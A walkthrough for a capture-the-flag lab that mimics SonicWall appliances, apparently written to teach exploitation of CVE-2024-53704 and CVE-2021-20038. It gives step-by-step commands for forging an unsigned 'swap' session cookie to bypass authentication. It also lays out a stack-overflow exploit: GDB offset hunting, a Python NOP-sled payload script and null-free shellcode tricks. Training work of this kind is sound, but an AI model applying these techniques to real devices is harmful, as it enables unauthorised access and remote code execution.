# SonicWall Vulnerable Lab — Walkthrough

Step-by-step guide to exploiting both CVEs. **Try the challenges yourself first** using the skeleton exploits in `exploits/` before reading the solutions below.

---

## Setup

```bash
cd lab
docker-compose up --build -d
```

Verify both containers are running:

```bash
docker ps --filter "name=sonicwall"
```

You should see `sonicwall-sma100` (ports 8443, 8081) and `sonicwall-sslvpn` (port 4433).

Accept the self-signed certificate warnings in your browser — the certs intentionally mimic real SonicWall devices (CN=192.168.168.168, O=HTTPS Management Certificate for SonicWALL).

---

## Challenge 1: CVE-2024-53704 — SSLVPN Auth Bypass (Medium)

**Target:** `https://localhost:4433`
**Goal:** Access the admin dashboard and capture the flag without valid credentials.

### Step 1: Reconnaissance

Visit the login page:

```bash
curl -sk https://localhost:4433/auth.html | head -20
```

The login form uses fields `userName` and `pwd` — standard SonicWall pattern, no CSRF token.

Try accessing a protected page:

```bash
curl -sk -o /dev/null -w "%{http_code}\n" https://localhost:4433/dashboard
# 302 — redirected to login
```

### Step 2: Observe Cookie Handling

The server uses a cookie called `swap` for session management. Test how it handles different inputs:

```bash
# No cookie → 302 redirect
curl -sk -o /dev/null -w "%{http_code}\n" https://localhost:4433/cgi-bin/welcome

# Garbage cookie → 401 Unauthorized
curl -sk -o /dev/null -w "%{http_code}\n" --cookie "swap=garbage" https://localhost:4433/cgi-bin/welcome

# Valid base64, invalid content → 401
curl -sk -o /dev/null -w "%{http_code}\n" --cookie "swap=$(echo -n 'test' | base64)" https://localhost:4433/cgi-bin/welcome
```

Key observation: the server gives **different status codes** depending on whether a `swap` cookie is present and how it's formatted. This differential behavior is a clue that the server is processing the cookie content.

### Step 3: Understand the Cookie Format

The `swap` cookie is base64-encoded JSON. The server:
1. Base64-decodes the cookie
2. Parses it as JSON
3. Checks for authentication fields

Try a well-formed but unauthenticated cookie:

```bash
COOKIE=$(python3 -c 'import base64,json; print(base64.b64encode(json.dumps({"username":"admin","authenticated":False}).encode()).decode())')
curl -sk -o /dev/null -w "%{http_code}\n" --cookie "swap=$COOKIE" https://localhost:4433/cgi-bin/welcome
# 401 — authenticated field is False
```

### Step 4: Discover the Bypass

The critical question: does the server verify the cookie's integrity? Try setting `authenticated: True`:

```bash
FORGED=$(python3 -c 'import base64,json; print(base64.b64encode(json.dumps({"username":"admin","authenticated":True}).encode()).decode())')
echo "Forged cookie: $FORGED"
echo "Decoded: $(echo $FORGED | base64 -d)"

curl -sk -o /dev/null -w "%{http_code}\n" --cookie "swap=$FORGED" https://localhost:4433/virtual-office/
# 200 — we're in!
```

**The vulnerability:** The server's HMAC signature verification is conditional. It only checks the signature if a `sig_version` field exists in the JSON payload. By omitting `sig_version`, the signature check is skipped entirely, and the server accepts our forged cookie as valid.

### Step 5: Capture the Flag

```bash
curl -sk --cookie "swap=$FORGED" https://localhost:4433/dashboard | grep -oE 'FLAG\{[^}]+\}'
```

**Flag:** `FLAG{CVE-2024-53704_SSLVPN_auth_bypass_via_cookie_forgery}`

### Step 6: Verify the Fix

Confirm that including `sig_version` triggers HMAC checking (and fails with our fake signature):

```bash
SIGNED=$(python3 -c 'import base64,json; print(base64.b64encode(json.dumps({"username":"admin","authenticated":True,"sig_version":2,"sig":"fakesig"}).encode()).decode())')
curl -sk -o /dev/null -w "%{http_code}\n" --cookie "swap=$SIGNED" https://localhost:4433/dashboard
# 302 — rejected! HMAC verification kicked in and our fake signature failed.
```

---

## Challenge 2: CVE-2021-20038 — Stack Buffer Overflow (Hard)

**Target:** `https://localhost:8443`
**Goal:** Achieve remote code execution and read `/root/flag.txt`.

### Step 1: Reconnaissance

Confirm the CGI endpoints exist:

```bash
curl -sk -o /dev/null -w "%{http_code}\n" https://localhost:8443/cgi-bin/sslvpnclient
# 302 — endpoint exists, redirects to login without a query string

curl -sk https://localhost:8443/cgi-bin/sslvpnclient?hello
# 200 — processes the query string and returns HTML
```

The CGI binary reads the `QUERY_STRING` environment variable (set by Apache `mod_cgi` from the URL) and processes it. With no query string, it redirects. With a query string, it processes and returns output.

### Step 2: Confirm the Vulnerability

Send increasingly long query strings to observe behavior:

```bash
# Normal (100 bytes)
python3 -c "print('A'*100)" | xargs -I{} curl -sk -o /dev/null -w "100 bytes: %{http_code}\n" "https://localhost:8443/cgi-bin/sslvpnclient?{}"

# Large but within buffer (3000 bytes)
python3 -c "print('A'*3000)" | xargs -I{} curl -sk -o /dev/null -w "3000 bytes: %{http_code}\n" "https://localhost:8443/cgi-bin/sslvpnclient?{}"

# Buffer boundary (4096+ bytes) — may cause a crash
python3 -c "print('A'*4200)" | xargs -I{} curl -sk -o /dev/null -w "4200 bytes: %{http_code}\n" "https://localhost:8443/cgi-bin/sslvpnclient?{}" 2>&1
```

At ~4100+ bytes, the binary crashes (connection reset or 500 error) because `strcpy()` has overflowed the 4096-byte stack buffer and corrupted the saved return address.

### Step 3: Find the Buffer Address with GDB

Shell into the container and use GDB to find exact stack addresses:

```bash
docker exec -it sonicwall-sma100 bash
```

Inside the container:

```bash
export QUERY_STRING="AAAA"
export REQUEST_METHOD="GET"
gdb /usr/lib/cgi-bin/sslvpnclient
```

In GDB:

```
(gdb) break process_query
(gdb) run
(gdb) print &buffer
# Note this address — this is where your NOP sled lands

(gdb) info frame
# Shows the saved EIP (return address) location

(gdb) print $ebp
# Note EBP value

(gdb) x/x $ebp+4
# This is the saved return address you need to overwrite
```

Record:
- **Buffer address** (e.g., `0xbfffd000`) — target for the NOP sled
- **Return address location** — at `buffer + 4096 + 4` bytes into your payload

### Step 4: Build the Exploit

The payload layout:

```
[NOP sled (large)] + [shellcode] + [padding to offset 4100] + [return address]
```

Key constraints:
- **No null bytes** in the payload — `strcpy()` stops at `\x00`
- **Return address** must point somewhere into the NOP sled
- **Shellcode** must be 32-bit x86 Linux (the binary is compiled with `-m32`)

Create the exploit (or use `exploits/skeleton_bof.py` as a starting point):

```python
import struct, urllib.parse, requests

BUFFER_SIZE = 4096
OFFSET_TO_RET = BUFFER_SIZE + 4  # buffer + saved EBP

# Your shellcode here (must be null-free, 32-bit x86)
# This example runs: execve("/bin//sh", ["/bin//sh", "-c", "cat /root/flag.txt"], NULL)
SHELLCODE = b"\x31\xc0\x50..."  # See solutions/exploit_bof.py for full shellcode

# Return address — must point into the NOP sled (use GDB value)
RET_ADDR = 0xBFFFD800  # ADJUST THIS based on your GDB output

nop_sled = b"\x90" * (BUFFER_SIZE - len(SHELLCODE) - 256)
padding = b"A" * (OFFSET_TO_RET - len(nop_sled) - len(SHELLCODE))
ret_addr = struct.pack("<I", RET_ADDR)

payload = nop_sled + SHELLCODE + padding + ret_addr
encoded = urllib.parse.quote(payload, safe="")

resp = requests.get(f"https://localhost:8443/cgi-bin/sslvpnclient?{encoded}", verify=False, timeout=10)
print(resp.text)  # Should contain the flag
```

### Step 5: Writing Null-Free Shellcode

The main challenge is building shellcode without any `\x00` bytes. Techniques:

- Use `xor eax, eax` (2 bytes: `\x31\xc0`) instead of `mov eax, 0` (5 bytes, contains nulls)
- Build strings on the stack by pushing dwords (avoid embedded nulls by padding with non-null chars and patching)
- Use `push eax` after `xor eax, eax` to push null terminators onto the stack (opcode `\x50` is not null)

Example: to build the string "-c\0" without nulls:

```asm
push eax                    ; push 4 null bytes (string terminator)
push 0x4141632d             ; push "AA-c" (non-null dword)
mov [esp+2], al             ; patch byte at esp+2 to 0x00 → "-c\0A"
```

### Step 6: Debugging Failed Exploits

If the binary crashes but you don't get output:

```bash
docker exec -it sonicwall-sma100 bash

# Run the CGI binary under GDB with your payload as QUERY_STRING
export REQUEST_METHOD="GET"
export QUERY_STRING=$(python3 -c "print('A'*4100 + 'BBBB')")
gdb /usr/lib/cgi-bin/sslvpnclient

(gdb) run
# Should crash with SIGSEGV at address 0x42424242 (BBBB)
# This confirms you control EIP at exactly offset 4100

(gdb) x/100x $esp
# Examine the stack to see your NOP sled and shellcode
```

### Step 7: Capture the Flag

When the shellcode executes correctly, Apache captures its stdout as CGI output. The response body will contain:

**Flag:** `FLAG{CVE-2021-20038_SMA100_RCE_via_stack_buffer_overflow}`

---

## Running the Audit Toolkit Against the Lab

The lab containers replicate real SonicWall response patterns, so the audit toolkit detects them as vulnerable:

```bash
# From the project root
echo "yes" | python3 sonicwall_audit.py -t localhost -p 8443 -v
echo "yes" | python3 validate_cves.py -t localhost -p 8443 --cve 2021-20038 -v
echo "yes" | python3 validate_cves.py -t localhost -p 4433 --cve 2024-53704 -v
```

Expected results:
- `sonicwall_audit.py` → 15 findings (2 Critical, 1 High)
- CVE-2021-20038 validator → LIKELY VULNERABLE (35%)
- CVE-2024-53704 validator → LIKELY VULNERABLE (45%)

---

## Cleanup

```bash
cd lab
docker-compose down              # Stop containers
docker-compose down --rmi all    # Stop and remove images
docker volume prune              # Remove orphaned volumes
```
